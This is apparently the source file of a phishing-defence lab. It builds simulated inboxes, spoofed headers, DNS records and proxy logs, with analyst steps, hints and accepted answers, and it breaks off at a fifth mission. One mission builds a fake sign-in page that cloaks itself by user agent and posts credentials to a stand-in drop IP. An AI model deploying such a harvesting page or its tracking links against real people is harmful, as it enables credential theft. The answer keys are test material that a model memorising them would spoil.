import { soc, opsUser, opsSudo, strong, PageSite } from '../../engine/kit.js';
import {
  addInbox,
  compose,
  deliver,
  dmarcPolicy,
  domainOf,
  mailHost,
  mailLogin,
  orderLog,
  sortedRows,
  spf,
  takes,
  CLIENTS,
} from '../../engine/mail.js';
import { b64e, pick, rand } from '../../engine/util.js';
import { flagFor, submitStep } from '../helpers.js';

const SOC = { entry: { host: 'soc', user: 'analyst' } },
  HOME = '/home/analyst',
  MIN = 60000,
  MX = 'mx1.tayri.lab',
  MX_IP = '10.10.10.25',
  LAB = 'tayri.lab';
const own = (c) => ({ c, owner: 'analyst', group: 'analyst' });
const shuffle = (a) =>
  a
    .map((v) => [Math.random(), v])
    .sort((p, q) => p[0] - q[0])
    .map((p) => p[1]);
/* today, or yesterday when that would still be to come */
const at = (h, m) => {
  const d = new Date();
  d.setHours(h, m, rand(1, 58), 0);
  if (d.getTime() > Date.now()) d.setDate(d.getDate() - 1);
  return d.getTime();
};
const cap = (s) => s[0].toUpperCase() + s.slice(1);
const isoDay = (t) => {
  const d = new Date(t);
  return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}-${String(d.getDate()).padStart(2, '0')}`;
};
/* a message as our own server hands it over: the line it wrote itself is on top */
const outside = (ip, name, t, helo = name) => ({ from: helo, name, ip, by: MX, t });
const inside = (who, ip, t) => ({ from: `desk-${who}.${LAB}`, name: `desk-${who}.${LAB}`, ip, by: MX, t });
const webHost = (w, name, ip, dns, pages, role = 'Website') => {
  const site = new PageSite(pages);
  return w.addHost({
    name,
    ip,
    dns,
    role,
    services: [
      { name: 'nginx', port: 443, site },
      { name: 'http', product: 'nginx', port: 80, site, user: 'www-data' },
    ],
  });
};
const check = 'labcheck   then   submit FLAG{...}';

export const PHISHING = [
  {
    id: 'ph-inbox',
    track: 'Phishing',
    level: 1,
    time: 14,
    title: 'Sort a suspicious inbox',
    brief: `Today you are the security desk of Tayri. Colleagues have forwarded nine messages that looked strange to them. Some are **phishing**: fakes that are after a password or money. Others are real, and somebody is waiting for an answer.\n\nReporting everything is not the safe choice. If you throw away the real messages, people stop asking you.\n\nA mail program shows a friendly **name**, but anyone can choose that name freely. What counts is the **address** behind it and the place a **link** really leads to. Read a domain from right to left: in \`tayri.lab.login.example\` the owner is \`login.example\`, and the rest is decoration.\n\nThe messages are in the **Mail** window on workspace 2 (**Alt+2**), and as files in \`~/inbox\`. The partners of the company are in \`~/contacts.txt\`.`,
    build(w) {
      const flag = (this._flag = flagFor('judge-the-sender'));
      const bad = `203.0.113.${rand(20, 90)}`,
        day = pick([2, 3, 4]),
        to = (n) => `${cap(n)} <${n}@${LAB}>`,
        fee = (this._parcel = `${pick(['parcel-fees', 'redelivery-desk', 'customs-pay'])}.example`),
        trap = (this._host = `intranet.tayri.lab.${pick(['mailbox-check', 'storage-help', 'webmail-care'])}.example`);
      soc(w, {
        files: {
          [`${HOME}/contacts.txt`]: own(
            `WHO WE WORK WITH\n\nOurselves   tayri.lab              the intranet is intranet.tayri.lab\nParcels     swiftcrate.example     tracking is at track.swiftcrate.example\nPayslips    paydesk.example        once a month, always with a link\n\nRhea Sand runs the company and writes from rhea@tayri.lab.\n`,
          ),
        },
      });
      webHost(w, 'intranet', '10.10.10.35', ['intranet.tayri.lab'], { '*': '<h1>Tayri intranet</h1>' }, 'Intranet');
      const all = shuffle([
        {
          k: 'g-password',
          from: `Tayri IT <it@${LAB}>`,
          subject: `Your password expires in ${day} days`,
          text: `Hello Nora,\n\nyour password is a year old and expires in ${day} days. Please choose a new one on the [intranet](https://intranet.tayri.lab/password), or open the intranet the way you always do.\n\nTayri IT`,
          ip: '10.10.10.26',
          host: 'mail01.tayri.lab',
        },
        {
          k: 'g-parcel',
          from: 'Swiftcrate <noreply@track.swiftcrate.example>',
          subject: 'Your parcel arrives tomorrow',
          text: 'Parcel 4471-90 is on its way and arrives tomorrow between 9 and 12.\n\n[Follow the parcel](https://track.swiftcrate.example/4471-90)\n\nThere is nothing to pay.',
          ip: '198.51.100.31',
          host: 'out.swiftcrate.example',
        },
        {
          k: 'g-boss',
          from: `Rhea Sand <rhea@${LAB}>`,
          subject: 'URGENT: slides before three',
          text: 'I need the slides for the bank before three, whatever state they are in. Put them on the shared drive, please.\n\nSorry for the rush!\nRhea',
          ip: '10.10.20.31',
          host: `desk-rhea.${LAB}`,
        },
        {
          k: 'g-payslip',
          from: 'Paydesk <no-reply@paydesk.example>',
          subject: 'Your payslip is ready',
          text: 'The payslip for last month is ready.\n\n[Open the payslip](https://paydesk.example/documents)\n\nYou sign in with your usual Paydesk account. This is an automatic message.',
          ip: '198.51.100.44',
          host: 'mail.paydesk.example',
        },
        {
          k: 'f-parcel',
          fake: true,
          from: `Swiftcrate <service@swiftcrate.${fee}>`,
          subject: 'Your parcel is waiting for you',
          text: `We could not deliver your parcel because 1.99 in customs fees is still open.\n\n[Pay and release the parcel](https://swiftcrate.${fee}/release)\n\nAfter 24 hours the parcel goes back.`,
          ip: bad,
          host: `swiftcrate.${fee}`,
        },
        {
          k: 'f-mailbox',
          fake: true,
          from: `Tayri IT <it@tayri-lab.example>`,
          subject: 'Your mailbox is 98 percent full',
          text: `New messages will be rejected from tonight.\n\nSign in to get more space: [https://intranet.tayri.lab/mailbox](https://${trap}/mailbox)\n\nTayri IT`,
          ip: bad,
          host: 'tayri-lab.example',
        },
        {
          k: 'f-boss',
          fake: true,
          from: 'Rhea Sand <rhea.sand.office@quickpost.example>',
          subject: 'Are you at your desk?',
          text: 'I am in a meeting and cannot talk. Can you get five gift cards for a client, 100 each, and send me the codes here? Please keep it between us, it is a surprise.\n\nRhea',
          ip: '198.51.100.90',
          host: 'web.quickpost.example',
        },
        {
          k: 'f-payslip',
          fake: true,
          from: 'Paydesk <no-reply@paydesk.example>',
          back: `bounce@${fee}`,
          subject: 'Correction to your payslip',
          text: `There was a mistake in your last payslip. You are owed 214.60.\n\n[Confirm your bank account](https://paydesk.example@${bad}/documents)\n\nThis is an automatic message.`,
          ip: bad,
          host: 'mail.paydesk.example',
          unknown: true,
        },
        {
          k: 'f-signin',
          fake: true,
          from: 'Tayri Security <alerts@tayri.lab.signin-notice.example>',
          subject: 'New sign-in to your account',
          text: 'Somebody signed in to your account from another country.\n\nIf this was not you, [lock your account now](https://tayri.lab.signin-notice.example/lock). You will be asked for your current password.',
          ip: bad,
          host: 'signin-notice.example',
        },
      ]);
      addInbox(
        w,
        w.hosts.soc,
        'analyst',
        all.map((m, i) => {
          const t = at(8, 5 + i * 11);
          return {
            fake: !!m.fake,
            raw: compose({
              ...m,
              to: to('nora'),
              t,
              returnPath: m.back,
              route: [outside(m.ip, m.unknown ? 'unknown' : m.host, t + 2000, m.host)],
            }),
          };
        }),
        { sort: true },
      );
      const n = (k) => all.findIndex((m) => m.k === k) + 1;
      this._two = [n('g-parcel'), n('f-parcel')].sort((a, b) => a - b);
      this._full = n('f-mailbox');
      return SOC;
    },
    audit: sortedRows,
    steps: [
      {
        do() {
          return `Messages ${this._two[0]} and ${this._two[1]} both say they come from **Swiftcrate**. Compare the addresses behind the name with \`contacts.txt\`. Which **domain** sent the fake one?`;
        },
        hint: 'cat contacts.txt   then   grep "^From" inbox/*.eml   The address is the part between < and >.',
        ask: {
          accept() {
            return [this._parcel, `swiftcrate.${this._parcel}`, `service@swiftcrate.${this._parcel}`];
          },
          why: 'The word swiftcrate in front means nothing. Whoever owns a domain can put any word there.',
          nope: 'The real one ends in swiftcrate.example. Read both domains from right to left.',
        },
      },
      {
        do() {
          return `Message ${this._full} shows the address of the intranet as a link. The text of a link and its target are two different things. To which **machine** does it really lead?`;
        },
        hint: 'grep href inbox/*.eml   The target stands after href=, the text you see between > and <.',
        ask: {
          accept() {
            return [
              this._host,
              `https://${this._host}/mailbox`,
              `https://${this._host}`,
              this._host.split('.').slice(-2).join('.'),
            ];
          },
          why: 'It begins like the intranet and belongs to somebody else. In a mail program, rest the mouse on a link to see this.',
          nope: 'Take the part between https:// and the next slash, from the href of that message.',
        },
      },
      {
        do: 'Now decide about all nine. Use the buttons in the **Mail** window, or `report NUMBER` and `keep NUMBER`. `labcheck` tells you whether everything is sorted well, but not where a mistake is.',
        hint: 'inbox   lists them, and   cat inbox/3.eml   shows one in full. Look at the owner of the domain it came from, at the owner of each link, and at what the message wants from you. Anything in front of an @ inside a link is decoration too.',
        check: (p) => sortedRows(p.w).every((r) => r[0]),
      },
      submitStep('Get the flag and submit it.', check),
    ],
  },
  {
    id: 'ph-trace',
    track: 'Phishing',
    level: 2,
    time: 15,
    title: 'Trace an email to its sender',
    brief: `Rhea Sand has asked the whole sales team for the customer list. Rhea says: "I never wrote that."\n\nThe sender line of an email is only text, like the sender on a paper envelope. But on the way, every mail server writes a **Received** line on **top** of the message: who handed it over, from which address, and when. Read from the bottom up, these lines are the route.\n\nThere is a catch. Whoever sends a message can put invented Received lines in it from the start. Only the lines written by servers you **trust** count, and the last address you can believe is the one your own server saw.\n\nMessage 1 is the strange one. Message 2 is a real one from Rhea. The others came in on the same day.`,
    build(w) {
      const flag = (this._flag = flagFor('last-trusted-hop')),
        ip = (this._ip = `203.0.113.${rand(100, 240)}`),
        abuse = (this._abuse = `abuse@${pick(['coldrack', 'nimbuslot', 'farhost'])}.example`),
        back = (this._back = `rhea.sand@${pick(['quickpost', 'mailhop', 'postbox-one'])}.example`);
      soc(w, {
        files: {
          [`${HOME}/servers.txt`]: own(
            `OUR MAIL SERVERS\n\nmx1.tayri.lab      10.10.10.25    takes all mail from outside\nmail01.tayri.lab   10.10.10.26    keeps the mailboxes\n\nThere are no others.\n\nTo block a sender, log in with  ssh ops@mx1  and add a line to\n${CLIENTS}\n`,
          ),
        },
      });
      const PARTNERS = ['198.51.100.31', '198.51.100.44'];
      mailHost(w, { name: 'mx1', ip: MX_IP, dns: [MX], users: opsUser, sudoers: opsSudo, blocked: ['203.0.113.7'] });
      w.addHost({ name: 'mail01', ip: '10.10.10.26', dns: ['mail01.tayri.lab'], role: 'Mailboxes' });
      w.whois = {
        [ip]: `inetnum:      203.0.113.96 - 203.0.113.255\nnetname:      RENTED-SERVERS\ndescr:        Servers for rent by the hour\nabuse-mailbox: ${abuse}\nremarks:      Please send the full headers with every report`,
        ...Object.fromEntries(
          PARTNERS.map((p) => [
            p,
            'inetnum:      198.51.100.0 - 198.51.100.127\nnetname:      OFFICE-LINES\nabuse-mailbox: help@officelines.example',
          ]),
        ),
      };
      const t0 = at(8, 40),
        keep = (from, t) => ({ from, name: from, ip: MX_IP, by: 'mail01.tayri.lab', t });
      const lie = compose({
        from: `Rhea Sand <rhea@${LAB}>`,
        replyTo: `Rhea Sand <${back}>`,
        returnPath: `rhea@${LAB}`,
        to: `Sales <sales@${LAB}>`,
        subject: 'Customer list, today please',
        t: t0,
        route: [
          keep(MX, t0 + 9000),
          outside(ip, 'unknown', t0 + 6000, `desk-rhea.${LAB}`),
          { from: `desk-rhea.${LAB}`, name: `desk-rhea.${LAB}`, ip: '10.10.20.31', by: `relay.${LAB}`, t: t0 + 2000 },
        ],
        text: 'Please send me the full customer list as a table before noon. Just answer this message.\n\nRhea',
      });
      const real = compose({
        from: `Rhea Sand <rhea@${LAB}>`,
        to: `Sales <sales@${LAB}>`,
        subject: 'Cake at three',
        t: t0 - 90 * MIN,
        route: [keep(MX, t0 - 90 * MIN + 3000), inside('rhea', '10.10.20.31', t0 - 90 * MIN + 1000)],
        text: 'Tove has been here for five years today. There is cake at three in the kitchen.\n\nRhea',
      });
      const from = (name, address, src, host, subject, text, k) => {
        const t = t0 + k * 13 * MIN;
        return compose({
          from: `${name} <${address}>`,
          to: `Sales <sales@${LAB}>`,
          subject,
          text,
          t,
          route: [keep(MX, t + 5000), outside(src, host, t + 2000, host === 'unknown' ? address.split('@')[1] : host)],
        });
      };
      const MORE = [
        [
          'Swiftcrate',
          'noreply@track.swiftcrate.example',
          PARTNERS[0],
          'out.swiftcrate.example',
          'Pickup confirmed',
          'We collect four parcels today at 16:00.',
        ],
        [
          'Tayri Accounts',
          `accounts@${LAB}`,
          ip,
          'unknown',
          'New form for expenses',
          'Please fill in the new form with your bank details by answering this message.',
        ],
        [
          'Paydesk',
          'no-reply@paydesk.example',
          PARTNERS[1],
          'mail.paydesk.example',
          'Your payslip is ready',
          'The payslip for last month is ready.',
        ],
        [
          'Marek',
          `marek@${LAB}`,
          '10.10.20.44',
          `desk-marek.${LAB}`,
          'Strange visitor in the web log',
          `Has anybody seen the address ${ip} before? It looked at our staff page for an hour yesterday.`,
        ],
        [
          'Ines',
          `ines@${LAB}`,
          '10.10.20.37',
          `desk-ines.${LAB}`,
          'Lunch',
          'Soup or noodles? I am going at half past twelve.',
        ],
      ];
      const extra = (this._extra = rand(1, 2));
      if (extra === 2)
        MORE.push([
          'Swiftcrate',
          'billing@swiftcrate.example',
          ip,
          'unknown',
          'Open invoice',
          'Our bank account has changed. Please answer this message and we will send you the new one.',
        ]);
      addInbox(w, w.hosts.soc, 'analyst', [
        { raw: lie },
        { raw: real },
        ...shuffle(MORE).map((m, k) => ({ raw: from(...m, k + 1) })),
      ]);
      return SOC;
    },
    audit(w) {
      const h = w.hosts.mx1,
        ok = (ip) => takes(w, h, { ip, from: 'x@partner.example' }).ok;
      return [
        [!ok(this._ip), 'mx1 refuses the address the fake came from'],
        [!ok('203.0.113.7'), 'the address that was blocked before is still blocked'],
        [
          ok('198.51.100.31') && ok('198.51.100.44') && ok('10.10.20.31'),
          'mail from partners and colleagues still arrives',
        ],
      ];
    },
    steps: [
      {
        do: 'Look at the headers of message 1. The name and the address in the **From** line are right. But to which **address** would an answer go?',
        hint: 'grep "^Reply-To" inbox/1.eml   or read all the headers with   head -20 inbox/1.eml',
        ask: {
          accept() {
            return this._back;
          },
          why: 'That is the plan: everything looks like Rhea until you press Reply.',
          nope: 'It is the address on the Reply-To line.',
        },
      },
      {
        do: 'Now the route. Compare the **Received** lines with `servers.txt`. One line claims to be written **by** a server that does not exist. What is the name of that server?',
        hint: 'cat servers.txt   then   head -20 inbox/1.eml   Look at the name after "by".',
        ask: {
          accept: ['relay.tayri.lab', 'relay'],
          why: 'The sender put that line in to make it look like mail from inside. Everything from there down is invented.',
          nope: 'servers.txt lists the real ones. One name after "by" is not on it.',
        },
      },
      {
        do: 'So the line above it is the last one you can believe: `mx1` wrote it, and it notes the address it was really talking to. From which **IP address** did the message come in?',
        hint: 'grep "^Received" inbox/1.eml   The address is in the square brackets, on the line in the middle.',
        ask: {
          accept() {
            return this._ip;
          },
          why: 'The name in front of the brackets is what the sender said. The number in the brackets is what mx1 saw.',
          nope: 'Not the lowest line, and not one of our own addresses. Take the number that mx1 saw.',
        },
      },
      {
        do: 'Who is responsible for that address? Look it up in the public register. To which **address** do you send a complaint?',
        hint: 'whois ADDRESS   Read the line "abuse-mailbox".',
        ask: {
          accept() {
            return this._abuse;
          },
          why: 'The provider can switch the machine off. Send the full headers along, because they are the proof.',
          nope: 'It is on the abuse-mailbox line.',
        },
      },
      {
        do: 'Whoever sends one fake often sends more. Besides message 1, **how many** messages in the inbox came in from the same address? Count only what mx1 saw, not where the number is only mentioned.',
        hint: 'grep "\\[ADDRESS\\]" inbox/*.eml   The square brackets appear only in Received lines. Do not count message 1.',
        ask: {
          accept() {
            return [String(this._extra), ['', 'one', 'two'][this._extra]];
          },
          why: 'Another name, the same machine. An address ties messages together that look unrelated.',
          nope: 'One message only talks about the address. And message 1 itself does not count.',
        },
      },
      {
        do: `Block the address on the mail server \`mx1\`. Add a line to \`${CLIENTS}\` and let postfix read it. Leave the line that is already there alone.`,
        hint: `ssh ops@mx1   then   echo "ADDRESS REJECT" | sudo tee -a ${CLIENTS}   then   sudo systemctl reload postfix`,
        check: (p) => p._mission.audit(p.w).every((r) => r[0]),
      },
      submitStep('Check the result and submit the flag.', check),
    ],
  },
  {
    id: 'ph-auth',
    track: 'Phishing',
    level: 3,
    time: 18,
    title: 'Stop others from using your name',
    brief: `The supplier **Northpeak** writes to you often. This week four messages came in its name, and not all are real.\n\nThree records in DNS help you to tell:\n\n- **SPF** lists the machines that may send for a domain\n- **DKIM** is a signature that the sending server adds to a message\n- **DMARC** says what should happen to a message when neither of them fits the domain in the **From** line\n\nFirst you use the records of Northpeak to judge the four messages by hand. Then you look at your own domain, \`tayri.lab\`. At the moment the whole world may send mail in its name.`,
    build(w) {
      const flag = (this._flag = flagFor('nobody-but-us')),
        direct = (this._direct = `198.51.100.${rand(20, 29)}`),
        fleet = `198.51.100.${rand(66, 77)}`,
        bad = (this._bad = `203.0.113.${rand(20, 200)}`),
        near = (this._near = `northpeak-${pick(['orders', 'billing', 'trade'])}.example`);
      soc(w, {
        files: {
          [`${HOME}/senders.txt`]: own(
            `WHO SENDS MAIL AS tayri.lab\n\n- Our own mail server, mx1. It is also the MX of the domain.\n- Postfleet, for the newsletter. They ask their customers to add\n  include:_spf.postfleet.example\n\nNobody else.\n\nThe records are on the DNS server (ssh ops@ns1), in\n/etc/bind/db.tayri.lab\nAfter a change:  sudo systemctl reload named\n`,
          ),
        },
      });
      const ns = w.addHost({
        name: 'ns1',
        ip: '10.10.10.2',
        dns: ['ns1.tayri.lab'],
        role: 'DNS server',
        users: opsUser,
        sudoers: opsSudo,
        services: [{ name: 'ssh' }, { name: 'named', product: 'BIND', version: '9.18', port: 53 }],
        files: {
          '/etc/bind/db.tayri.lab': `; records of tayri.lab. The @ stands for the domain itself.\n$TTL 300\n@        IN  NS   ns1.tayri.lab.\n@        IN  MX   10 ${MX}.\n@        IN  TXT  "v=spf1 +all"\n_dmarc   IN  TXT  "v=DMARC1; p=none; rua=mailto:postmaster@tayri.lab"\nns1      IN  A    10.10.10.2\nmx1      IN  A    ${MX_IP}\n`,
        },
      });
      w.addHost({ name: 'mx1', ip: MX_IP, dns: [MX], role: 'Mail server' });
      const OTHERS = {
        'northpeak.example': [
          ['MX', '10 mail.northpeak.example'],
          ['TXT', `v=spf1 ip4:${direct} include:_spf.postfleet.example -all`],
        ],
        '_dmarc.northpeak.example': [['TXT', 'v=DMARC1; p=reject; rua=mailto:dmarc@northpeak.example']],
        'mail.northpeak.example': [['A', direct]],
        '_spf.postfleet.example': [['TXT', 'v=spf1 ip4:198.51.100.64/28 -all']],
        [near]: [['TXT', `v=spf1 ip4:${bad} -all`]],
      };
      /* the records of tayri.lab come from the file, as the DNS server read it last */
      const load = () => {
        const Z = {};
        for (const l of ns.fs.read('/etc/bind/db.tayri.lab').split('\n')) {
          const m = l.match(/^(\S+)\s+(?:\d+\s+)?IN\s+(NS|MX|TXT|A|CNAME)\s+(.+?)\s*$/i);
          if (!m || l[0] === ';') continue;
          const n = m[1] === '@' ? LAB : m[1].endsWith('.') ? m[1].slice(0, -1) : `${m[1]}.${LAB}`,
            v = m[2].toUpperCase() === 'TXT' ? m[3].match(/^"([^"]*)"/)?.[1] : m[3].replace(/\.$/, '');
          if (v != null) (Z[n] ??= []).push([m[2].toUpperCase(), v]);
        }
        w.zone = { ...OTHERS, ...Z };
      };
      load();
      w.on((e) => {
        if (e.type === 'svc' && e.host === 'ns1' && e.name === 'named' && e.active) load();
      });
      const t = at(9, 10);
      const three = shuffle([
        {
          from: 'Northpeak Orders <orders@northpeak.example>',
          subject: 'Order 2207 has left our warehouse',
          text: 'Order 2207 is on its way. Six ropes and a box of carabiners.',
          src: [direct, 'mail.northpeak.example'],
        },
        {
          from: 'Northpeak News <news@northpeak.example>',
          back: 'bounce-8841@postfleet.example',
          subject: 'LAST CHANCE: 30 percent off all tents!!',
          text: 'Only until Sunday: [see all offers](https://northpeak.example/tents).\n\nYou receive this because you are a customer.',
          src: [fleet, `out${rand(3, 9)}.postfleet.example`],
        },
        {
          bad: true,
          from: 'Northpeak Orders <orders@northpeak.example>',
          subject: 'Order 2207: delivery address',
          text: 'We need to confirm the delivery address of order 2207. Please [sign in](https://northpeak.example.order-desk.example/2207) today.',
          src: [`203.0.113.${rand(201, 240)}`, 'unknown'],
        },
      ]);
      this._fake = three.findIndex((m) => m.bad) + 1;
      addInbox(w, w.hosts.soc, 'analyst', [
        ...three.map((m, i) => ({
          raw: compose({
            ...m,
            to: `Purchasing <purchasing@${LAB}>`,
            t: t + i * 17 * MIN,
            returnPath: m.back,
            route: [outside(m.src[0], m.src[1], t + i * 17 * MIN + 3000, m.bad ? 'mail.northpeak.example' : m.src[1])],
          }),
        })),
        {
          raw: compose({
            from: 'Northpeak Billing <billing@northpeak.example>',
            returnPath: `billing@${near}`,
            to: `Purchasing <purchasing@${LAB}>`,
            subject: 'Invoice 2207, second reminder',
            t: t + 70 * MIN,
            route: [outside(bad, `mail.${near}`, t + 70 * MIN + 3000)],
            auth: [MX, `spf=pass smtp.mailfrom=${near}`, 'dkim=none', 'dmarc=fail header.from=northpeak.example'],
            text: 'Invoice 2207 is still open. Please pay today to avoid extra costs.',
          }),
        },
      ]);
      return SOC;
    },
    audit(w) {
      const from = (ip) => spf(w, LAB, ip);
      return [
        [from(MX_IP) === 'pass', 'mail from our own server passes SPF'],
        [from('198.51.100.70') === 'pass', 'the newsletter from Postfleet passes SPF'],
        [from('203.0.113.50') === 'fail' && from('198.51.100.200') === 'fail', 'mail from anybody else fails SPF'],
        [['reject', 'quarantine'].includes(dmarcPolicy(w, LAB)), 'DMARC asks others to stop mail that fails'],
      ];
    },
    steps: [
      {
        do: 'Look up the SPF record of `northpeak.example`. It is a TXT record. Which **IP address** does it name directly?',
        hint: 'dig northpeak.example TXT   The address stands after ip4:',
        ask: {
          accept() {
            return [this._direct, `ip4:${this._direct}`];
          },
          why: 'That is the mail server of Northpeak itself. At the end, -all says: nobody else.',
          nope: 'Read the record that begins with v=spf1. The address follows ip4:',
        },
      },
      {
        do: 'The record also says `include`. That brings in the list of another company, which sends for Northpeak as well. Look up that name. Which **range** of addresses does it allow?',
        hint: 'dig _spf.postfleet.example TXT',
        ask: {
          accept: ['198.51.100.64/28', 'ip4:198.51.100.64/28'],
          why: 'A /28 holds 16 addresses, here .64 to .79. Companies often let a service send their newsletter.',
          nope: 'Ask for the TXT record of the name after include: and give the range with its slash.',
        },
      },
      {
        do: 'Now compare. Messages 1 to 3 all say they come from `northpeak.example`. Look at the address each one really came from. **Which message** came from a machine that is on neither list?',
        hint: 'grep "^Received" inbox/*.eml   Compare the numbers in the square brackets with the two answers before. ipcalc 198.51.100.64/28   shows where the range ends.',
        ask: {
          accept() {
            return [String(this._fake), `message ${this._fake}`, `${this._fake}.eml`, `inbox/${this._fake}.eml`];
          },
          why: 'The shouting advertisement is real, and the polite question is not. Tone proves nothing.',
          nope: 'One address is named directly, one is inside the range, and one is neither.',
        },
      },
      {
        do: 'For message 4 our server did the checks itself and wrote the result into the headers. It says `spf=pass`, and still the message is fake. For **which domain** did SPF pass?',
        hint: 'grep -A3 "^Authentication" inbox/4.eml   Look behind smtp.mailfrom=',
        ask: {
          accept() {
            return this._near;
          },
          why: 'The sender owns that domain, so of course it passes. People see the From line, which says something else. DMARC compares the two, and here it fails.',
          nope: 'It is the name after smtp.mailfrom=, not the one in the From line.',
        },
      },
      {
        do: 'Now your own domain. Its SPF record ends in `+all`, which allows everybody. On **ns1**, change the record so that only the senders in `senders.txt` are allowed, then reload the DNS server.',
        hint: "cat senders.txt   then   ssh ops@ns1   then   sudo sed -i 's/v=spf1 +all/v=spf1 mx include:_spf.postfleet.example -all/' /etc/bind/db.tayri.lab   then   sudo systemctl reload named",
        check: (p) =>
          p._mission
            .audit(p.w)
            .slice(0, 3)
            .every((r) => r[0]),
      },
      {
        do: 'SPF alone does not protect the From line. The DMARC record of `tayri.lab` says `p=none`: only watch. Change it so that others refuse mail that fails.',
        hint: "sudo sed -i 's/p=none/p=reject/' /etc/bind/db.tayri.lab   then   sudo systemctl reload named   and check it with   dig _dmarc.tayri.lab TXT",
        check: (p) => p._mission.audit(p.w)[3][0],
      },
      submitStep('Check the result and submit the flag.', check),
    ],
  },
  {
    id: 'ph-link',
    track: 'Phishing',
    level: 3,
    time: 16,
    title: 'Take a phishing link apart',
    brief: `A message with a link has reached the company. Where does it lead, what happens there, and did anybody fall for it?\n\nYou never open such a link in your browser. \`curl\` fetches a page as text: nothing runs, and nothing is filled in by accident.\n\nEven then, be careful with the link itself. Many contain a **personal code**. Whoever opens it tells the sender: this address exists, and somebody here clicks. So first find the code and leave it out.\n\nThe message is in \`~/inbox\`. The log of the company's web gateway is \`~/proxy.log\`. For encrypted connections it shows only the name of the site, as **CONNECT**.`,
    build(w) {
      const flag = (this._flag = flagFor('behind-the-curtain')),
        who = (this._who = pick(['ines.vik', 'sam.holm', 'tove.dal', 'nora.lie']) + '@' + LAB),
        code = (this._code = b64e(who)),
        login = (this._login = `tayri-${pick(['login', 'webmail', 'account'])}.example`),
        drop = (this._drop = `203.0.113.${rand(130, 220)}`);
      const staff = shuffle(['marek', 'yusuf', 'ada', 'bo', 'priya', 'oleg', 'dana']),
        victim = (this._victim = staff[0]),
        t0 = at(9, 20),
        clock = (t) => `${isoDay(t)} ${new Date(t).toTimeString().slice(0, 8)}`;
      const L = [];
      const add = (min, user, what, status = 200) => L.push([t0 + min * MIN + rand(0, 40) * 1000, user, what, status]);
      for (let i = 0; i < 46; i++)
        add(
          rand(-20, 90),
          pick([...staff, 'rhea', 'ines', 'sam']),
          pick([
            'CONNECT track.swiftcrate.example:443',
            'CONNECT paydesk.example:443',
            'CONNECT northpeak.example:443',
            'GET http://news.example/',
            'GET http://weather.example/today',
          ]),
        );
      add(31, staff[2], 'POST http://news.example/comment');
      staff.slice(0, 3).forEach((u, i) => {
        add(8 + i * 9, u, 'GET http://go.linkhop.example/r', 302);
        add(8.8 + i * 9, u, `CONNECT ${login}:443`);
      });
      add(10.5, victim, `POST http://${drop}/collect.php`, 302);
      L.sort((a, b) => a[0] - b[0]);
      soc(w, {
        files: {
          [`${HOME}/proxy.log`]: own(L.map(([t, u, x, s]) => `${clock(t)} ${u} ${x} ${s}`).join('\n') + '\n'),
        },
      });
      webHost(w, 'linkhop', `203.0.113.${rand(20, 60)}`, ['go.linkhop.example'], {
        '/r': () => ({ status: 302, headers: { Location: `https://${login}/portal` }, body: '' }),
      });
      webHost(w, 'login', `203.0.113.${rand(61, 120)}`, [login], {
        '*': (q) =>
          /mozilla|safari|chrome|firefox/i.test(q.headers['User-Agent'] || '')
            ? `<!doctype html>\n<!-- copied from intranet.tayri.lab, batch ${flag} -->\n<title>Tayri, sign in</title>\n<h1>Tayri</h1>\n<p>Your session has ended. Please sign in again.</p>\n<form method="post" action="http://${drop}/collect.php">\n  <input name="user"> <input name="pass" type="password">\n  <button>Sign in</button>\n</form>\n`
            : '<h1>This page is being built</h1>\n<p>Please come back later.</p>\n',
      });
      webHost(w, 'drop', drop, [], {
        '/collect.php': () => ({ status: 302, headers: { Location: 'https://intranet.tayri.lab/' }, body: '' }),
      });
      addInbox(w, w.hosts.soc, 'analyst', [
        {
          raw: compose({
            from: 'Tayri Documents <share@linkhop.example>',
            to: `<${who}>`,
            subject: 'A document was shared with you',
            t: t0,
            route: [outside(`203.0.113.${rand(20, 60)}`, 'out.linkhop.example', t0 + 2000)],
            text: `Rhea shared "Salaries next year" with you.\n\n[Open the document](http://go.linkhop.example/r?c=17&u=${code})\n\nThe link works until tonight.`,
          }),
        },
      ]);
      return SOC;
    },
    steps: [
      {
        do: 'Find the link in the message. At the end, after `u=`, is the personal code. It is ordinary Base64. What does it **say**?',
        hint: 'grep href inbox/1.eml   then   echo "CODE" | base64 -d   Put in what stands after u=',
        ask: {
          accept() {
            return this._who;
          },
          why: 'Every receiver gets a different link. Open it, and the sender knows exactly who took the bait.',
          nope: 'Copy only the part after u=, up to the closing quote, and decode it.',
        },
      },
      {
        do: 'Ask the first address where it would send you, **without** the personal code. Do not follow. Which **machine** is next?',
        hint: 'curl -I http://go.linkhop.example/r   -I asks only for the headers. Read the Location line.',
        ask: {
          accept() {
            return [this._login, `https://${this._login}/portal`, `https://${this._login}`, `${this._login}/portal`];
          },
          why: 'The first stop only passes you on. That hides the real page from filters that check the link in the mail.',
          nope: 'It is the name in the Location line, between https:// and the next slash.',
        },
      },
      {
        do: 'Fetch that page. It looks harmless, because it recognises `curl` and shows something else. Fetch it again and say that you are a **browser**.',
        hint: 'curl https://NAME/portal   then   curl -A "Mozilla/5.0" https://NAME/portal   -A sets the name your program gives itself.',
        check: (p) => p.out(/collect\.php/, /curl|wget/),
      },
      {
        do: 'Now you see the copy of your login page. Forms have an `action`: the place where the typed text goes. To which **IP address** would a password go?',
        hint: 'curl -s -A "Mozilla/5.0" https://NAME/portal | grep action',
        ask: {
          accept() {
            return [this._drop, `http://${this._drop}/collect.php`, `${this._drop}/collect.php`];
          },
          why: 'It is a different machine from the page, and after that the visitor lands on the real intranet. Most people believe they mistyped.',
          nope: 'It is in the form tag, after action=',
        },
      },
      {
        do: 'Three colleagues opened the page, and that alone costs nothing. Who also **sent** a password? Sending a form is a **POST**. Look in `proxy.log`.',
        hint: 'grep POST proxy.log   The name stands after the date and the time. Check where each POST went.',
        ask: {
          accept() {
            return this._victim;
          },
          why: 'This person needs a new password now, and a friendly word. People who are blamed do not report the next one.',
          nope: 'You need the line with POST and the address from the form.',
        },
      },
      submitStep(
        'The makers of the page left a comment in it. Comments in HTML stand between `<!--` and `-->`, and visitors never see them. Submit the flag in it.',
        'curl -s -A "Mozilla/5.0" https://NAME/portal | grep batch   then   submit FLAG{...}',
      ),
    ],
  },
  {
    id: 'ph-invoice',
    track: 'Phishing',
    level: 4,
    time: 15,
    title: 'The invoice that passes every check',
